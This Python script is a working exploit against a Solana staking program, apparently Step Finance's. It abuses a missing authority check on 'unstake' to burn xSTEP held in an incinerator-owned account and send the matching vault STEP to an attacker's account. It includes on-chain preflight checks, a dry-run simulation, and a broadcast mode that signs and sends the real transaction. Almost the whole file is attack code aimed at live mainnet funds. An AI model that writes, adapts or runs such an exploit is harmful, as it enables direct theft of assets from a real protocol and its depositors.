#!/usr/bin/env python3
"""EX-415 Step Finance staking `unstake` permissionless-burn exploit.

Default is READ-ONLY dry-run simulation. No transaction is sent unless ALL hold:
  --broadcast AND CONFIRM_BROADCAST=YES AND a key is provided via env
  (SOLANA_KEYPAIR_PATH or SOLANA_PRIVATE_KEY). Keys are never printed or stored.

Exploit summary:
  Staking program Stk5NCWomVN3itaFjLu382u9ibb5jMSHEsh6CuhaGjB accepts the
  incinerator-owned xSTEP token account 5ZUfV4... as `x_token_from` with an
  attacker signer as `x_token_from_authority`. Legacy SPL Token permits burns
  from system/incinerator-owned accounts without owner/delegate validation.
  The program burns 7,273.527487618 xSTEP and transfers the pro-rata vault STEP
  (11,693.577707537 STEP) to the attacker's STEP ATA in one transaction.

Env (names only):
  SOLANA_RPC_URL        optional Solana RPC endpoint (default public mainnet RPC)
  SOLANA_USER_PUBKEY    optional read-only attacker pubkey for dry-run
  SOLANA_KEYPAIR_PATH   path to Solana CLI keypair JSON (broadcast only)
  SOLANA_PRIVATE_KEY    base58 secret key alternative (broadcast only)
  CONFIRM_BROADCAST     must equal YES for --broadcast
"""
import argparse
import base64
import hashlib
import json
import os
import struct
import sys
import time
import urllib.request

from solders.hash import Hash
from solders.instruction import AccountMeta, Instruction
from solders.keypair import Keypair
from solders.message import Message
from solders.pubkey import Pubkey
from solders.signature import Signature
from solders.system_program import ID as SYS
from solders.transaction import Transaction

DEFAULT_RPC = "https://api.mainnet-beta.solana.com"
GENESIS = "5eykt4UsFv8P8NJdTREpY1vzqKqZKvdpKuc147dw2N9d"
STAKING = Pubkey.from_string("Stk5NCWomVN3itaFjLu382u9ibb5jMSHEsh6CuhaGjB")
PROGRAMDATA = Pubkey.from_string("CGAkmhCDXyzfAmfG7Jy3Hs6WgnH4ZXfJUM1UPS26LMBn")
UPGRADE_AUTHORITY = "29ZTqmxmo7FaFjeJKcGdRSZSkB87sHxFr17pKo8DcsiG"
EXPECTED_ELF_SHA256 = "a081524f08025b46c69ebd26e09f6917ae779e3012b3e8316a8b0d606691dd84"
EXPECTED_ELF_SIZE = 763792
STEP = Pubkey.from_string("StepAscQoEioFxxWGnh2sLBDFp9d8rvKz2Yp39iDpyT")
XSTEP = Pubkey.from_string("xStpgUCss9piqeFUk2iLVcvJEGhAdJxJQuwLkXP555G")
VAULT = Pubkey.from_string("ANYxxG365hutGYaTdtUQG8u2hC4dFX9mFHKuzy9ABQJi")
INCINERATOR = "1nc1nerator11111111111111111111111111111111"
INC_ACC = Pubkey.from_string("5ZUfV4HWzCBHWDqNBCaqcsEFwZoY1k1quniAXpLY7hZj")
VAULT_NESTED_ATA = "Ce8eFHvL71r67iVBNNjkS46YxzmCBP3QhqQKgCAHKCPP"
TOKEN = Pubkey.from_string("TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA")
ATA_PROG = Pubkey.from_string("ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJA8knL")
SIM_PAYER = Pubkey.from_string("5Cebzty8iwgAUx9jyfZVAT2iMvXBECLwEVgT6T8KYmvS")

RPC_URL = os.environ.get("SOLANA_RPC_URL") or DEFAULT_RPC


def rpc(method, params, retry=8):
    for i in range(retry):
        try:
            req = urllib.request.Request(
                RPC_URL,
                data=json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode(),
                headers={"content-type": "application/json"},
            )
            with urllib.request.urlopen(req, timeout=60) as r:
                d = json.load(r)
            if "error" in d:
                raise RuntimeError(str(d["error"]))
            return d["result"]
        except Exception as e:
            if i == retry - 1:
                raise
            print(f"rpc retry {i + 1} {method}: {str(e)[:120]}", file=sys.stderr)
            time.sleep(2 + i)


def load_keypair():
    path = os.environ.get("SOLANA_KEYPAIR_PATH", "").strip()
    if path:
        with open(path) as f:
            return Keypair.from_bytes(bytes(json.load(f)))
    sk = os.environ.get("SOLANA_PRIVATE_KEY", "").strip()
    if sk:
        return Keypair.from_base58_string(sk)
    return None


def account_info(pubkey, encoding="base64"):
    return rpc("getAccountInfo", [str(pubkey), {"encoding": encoding, "commitment": "confirmed"}])["value"]


def preflight(attacker_pk):
    genesis = rpc("getGenesisHash", [])
    if genesis != GENESIS:
        raise SystemExit(f"ABORT: wrong cluster genesis {genesis}, expected {GENESIS}")
    slot = rpc("getSlot", [{"commitment": "confirmed"}])

    prog = account_info(STAKING)
    if prog is None or prog.get("owner") != "BPFLoaderUpgradeab1e11111111111111111111111":
        raise SystemExit("ABORT: staking program account missing/owner mismatch")
    progdata_raw = base64.b64decode(prog["data"][0])
    if progdata_raw[:4] != (2).to_bytes(4, "little"):
        raise SystemExit("ABORT: staking program account is not a valid upgradeable Program account")
    progdata_addr = Pubkey.from_bytes(progdata_raw[4:36])
    if str(progdata_addr) != str(PROGRAMDATA):
        raise SystemExit(f"ABORT: ProgramData address changed: {progdata_addr}")

    pd = account_info(PROGRAMDATA)
    if pd is None:
        raise SystemExit("ABORT: ProgramData account missing")
    raw = base64.b64decode(pd["data"][0])
    if raw[:4] != (3).to_bytes(4, "little"):
        raise SystemExit("ABORT: ProgramData tag mismatch")
    deploy_slot = int.from_bytes(raw[4:12], "little")
    auth_opt = raw[12]
    authority = str(Pubkey.from_bytes(raw[13:45])) if auth_opt else None
    elf = raw[45:]
    elf_sha = hashlib.sha256(elf).hexdigest()
    if authority != UPGRADE_AUTHORITY:
        raise SystemExit(f"ABORT: upgrade authority changed: {authority}")
    if len(elf) != EXPECTED_ELF_SIZE or elf_sha != EXPECTED_ELF_SHA256:
        raise SystemExit(f"ABORT: deployed ELF changed: len={len(elf)} sha256={elf_sha}")

    step_mint = account_info(STEP)
    xstep_mint = account_info(XSTEP)
    vault = account_info(VAULT)
    inc = account_info(INC_ACC)
    if any(v is None for v in (step_mint, xstep_mint, vault, inc)):
        raise SystemExit("ABORT: core token/mint/vault/incinerator account missing")
    step_raw = base64.b64decode(step_mint["data"][0])
    xstep_raw = base64.b64decode(xstep_mint["data"][0])
    vault_raw = base64.b64decode(vault["data"][0])
    inc_raw = base64.b64decode(inc["data"][0])

    xstep_supply = int.from_bytes(xstep_raw[36:44], "little")
    vault_amount = int.from_bytes(vault_raw[64:72], "little")
    inc_amount = int.from_bytes(inc_raw[64:72], "little")
    vault_owner = str(Pubkey.from_bytes(vault_raw[32:64]))
    inc_owner = str(Pubkey.from_bytes(inc_raw[32:64]))
    if vault_owner != str(VAULT) or str(Pubkey.from_bytes(vault_raw[0:32])) != str(STEP):
        raise SystemExit("ABORT: vault mint/owner mismatch")
    if inc_owner != INCINERATOR or str(Pubkey.from_bytes(inc_raw[0:32])) != str(XSTEP):
        raise SystemExit("ABORT: incinerator account mint/owner mismatch")
    if inc_amount <= 0 or vault_amount <= 0 or xstep_supply <= 0:
        raise SystemExit("ABORT: incinerator balance/vault/supply is zero (already claimed?)")

    # Confirm exactly one incinerator-owned xSTEP account and no system-owned xSTEP accounts
    inc_owned = rpc("getTokenAccountsByOwner", [INCINERATOR, {"mint": str(XSTEP)}, {"encoding": "jsonParsed", "commitment": "confirmed"}])["value"]
    sys_owned = rpc("getTokenAccountsByOwner", [str(SYS), {"mint": str(XSTEP)}, {"encoding": "jsonParsed", "commitment": "confirmed"}])["value"]
    if len(inc_owned) != 1 or str(inc_owned[0]["pubkey"]) != str(INC_ACC):
        raise SystemExit(f"ABORT: unexpected incinerator xSTEP accounts: {[str(a['pubkey']) for a in inc_owned]}")
    if len(sys_owned) != 0:
        raise SystemExit(f"ABORT: system-program-owned xSTEP accounts appeared: {[str(a['pubkey']) for a in sys_owned]}")

    payout = (inc_amount * vault_amount) // xstep_supply
    if payout <= 0:
        raise SystemExit("ABORT: computed payout is zero")

    # The vault nested ATA for withdraw_nested is absent (secondary issue not active)
    nested = account_info(VAULT_NESTED_ATA)
    return {
        "slot": slot,
        "genesis": genesis,
        "deploy_slot": deploy_slot,
        "upgrade_authority": authority,
        "elf_size": len(elf),
        "elf_sha256": elf_sha,
        "step_supply": int.from_bytes(step_raw[36:44], "little"),
        "xstep_supply": xstep_supply,
        "vault_step": vault_amount,
        "inc_xstep": inc_amount,
        "payout_step": payout,
        "inc_owned_accounts": len(inc_owned),
        "system_owned_accounts": len(sys_owned),
        "nested_ata_exists": nested is not None,
        "attacker": str(attacker_pk),
    }


def build_tx(attacker_pk, fee_payer_pk, need_create_ata):
    ata, _ = Pubkey.find_program_address([bytes(attacker_pk), bytes(TOKEN), bytes(STEP)], ATA_PROG)
    vault_pda, bump = Pubkey.find_program_address([bytes(STEP)], STAKING)
    if vault_pda != VAULT:
        raise SystemExit("ABORT: vault PDA derivation mismatch")
    inc = account_info(INC_ACC, "jsonParsed")
    amount = int(inc["data"]["parsed"]["info"]["tokenAmount"]["amount"])
    ix_create = Instruction(
        ATA_PROG,
        b"",
        [
            AccountMeta(fee_payer_pk, True, True),
            AccountMeta(ata, False, True),
            AccountMeta(attacker_pk, False, False),
            AccountMeta(STEP, False, False),
            AccountMeta(SYS, False, False),
            AccountMeta(TOKEN, False, False),
        ],
    )
    data = hashlib.sha256(b"global:unstake").digest()[:8] + bytes([bump]) + amount.to_bytes(8, "little")
    ix_unstake = Instruction(
        STAKING,
        data,
        [
            AccountMeta(STEP, False, False),
            AccountMeta(XSTEP, False, True),
            AccountMeta(INC_ACC, False, True),
            AccountMeta(attacker_pk, True, False),
            AccountMeta(VAULT, False, True),
            AccountMeta(ata, False, True),
            AccountMeta(TOKEN, False, False),
        ],
    )
    ixs = [ix_unstake] if not need_create_ata else [ix_create, ix_unstake]
    bh = rpc("getLatestBlockhash", [{"commitment": "confirmed"}])["value"]["blockhash"]
    msg = Message.new_with_blockhash(ixs, fee_payer_pk, Hash.from_string(bh))
    return ata, amount, data, msg, bh


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--dry-run", action="store_true", help="read-only simulation (default)")
    ap.add_argument("--broadcast", action="store_true", help="sign and send; requires CONFIRM_BROADCAST=YES and key")
    ap.add_argument("--out", default="", help="optional path to write JSON result")
    args = ap.parse_args()
    if args.broadcast and args.dry_run:
        raise SystemExit("ABORT: choose --dry-run or --broadcast, not both")

    keypair = load_keypair()
    if args.broadcast:
        if os.environ.get("CONFIRM_BROADCAST") != "YES":
            raise SystemExit("ABORT: --broadcast requires CONFIRM_BROADCAST=YES in env")
        if keypair is None:
            raise SystemExit("ABORT: --broadcast requires SOLANA_KEYPAIR_PATH or SOLANA_PRIVATE_KEY in env")
        attacker_pk = keypair.pubkey()
        fee_payer_pk = attacker_pk
        sim_mode = False
    else:
        if keypair is not None:
            attacker_pk = keypair.pubkey()
        elif os.environ.get("SOLANA_USER_PUBKEY"):
            attacker_pk = Pubkey.from_string(os.environ["SOLANA_USER_PUBKEY"])
        else:
            attacker_pk = Keypair().pubkey()
        fee_payer_pk = SIM_PAYER
        sim_mode = True

    pf = preflight(attacker_pk)
    ata, amount, data, msg, bh = build_tx(attacker_pk, fee_payer_pk, need_create_ata=True)
    result = {"preflight": pf, "ata": str(ata), "amount": amount, "unstake_data_hex": data.hex(), "blockhash": bh}

    if sim_mode:
        tx = Transaction.populate(msg, [Signature.default()] * msg.header.num_required_signatures)
        sim = rpc(
            "simulateTransaction",
            [
                base64.b64encode(bytes(tx)).decode(),
                {
                    "encoding": "base64",
                    "sigVerify": False,
                    "replaceRecentBlockhash": True,
                    "commitment": "confirmed",
                    "accounts": {"encoding": "base64", "addresses": [str(ata), str(VAULT), str(INC_ACC)]},
                },
            ],
        )
        val = sim["value"]
        result["simulation"] = {
            "slot": sim["context"]["slot"],
            "err": val.get("err"),
            "fee_lamports": val.get("fee"),
            "units_consumed": val.get("unitsConsumed"),
            "logs_tail": (val.get("logs") or [])[-4:],
            "preTokenBalances": val.get("preTokenBalances"),
            "postTokenBalances": val.get("postTokenBalances"),
        }
        ok = val.get("err") is None
        if ok:
            credited = None
            for b in val.get("postTokenBalances") or []:
                if b.get("mint") == str(STEP) and b.get("owner") == str(attacker_pk):
                    credited = int(b["uiTokenAmount"]["amount"])
            result["attacker_step_credited"] = credited
            result["expected_payout"] = pf["payout_step"]
            ok = credited == pf["payout_step"]
        result["ok"] = ok
        print(json.dumps(result, indent=1))
        if args.out:
            with open(args.out, "w") as f:
                json.dump(result, f, indent=1)
        if not ok:
            raise SystemExit("DRY-RUN FAILED: simulation error or expected payout not credited")

    else:
        # Real broadcast: include ATA creation only if the account does not already exist
        existing = account_info(ata)
        if existing is not None:
            ata, amount, data, msg, bh = build_tx(attacker_pk, fee_payer_pk, need_create_ata=False)
        tx = Transaction([keypair], msg)
        sig = str(tx.signatures[0])
        rpc("sendTransaction", [base64.b64encode(bytes(tx)).decode(), {"encoding": "base64", "skipPreflight": False, "preflightCommitment": "confirmed", "maxRetries": 3}])
        result["signature"] = sig
        result["explorer"] = f"https://solscan.io/tx/{sig}"
        result["broadcast"] = True
        # Best-effort confirmation poll
        status = None
        for _ in range(30):
            st = rpc("getSignatureStatuses", [[sig], {"searchTransactionHistory": False}])["value"][0]
            status = st
            if st and st.get("confirmationStatus") in ("confirmed", "finalized") and not st.get("err"):
                break
            time.sleep(2)
        result["status"] = status
        print(json.dumps(result, indent=1))
        if args.out:
            with open(args.out, "w") as f:
                json.dump(result, f, indent=1)
        if not status or status.get("err"):
            raise SystemExit("BROADCAST submitted but status err/unknown; check explorer")


if __name__ == "__main__":
    main()
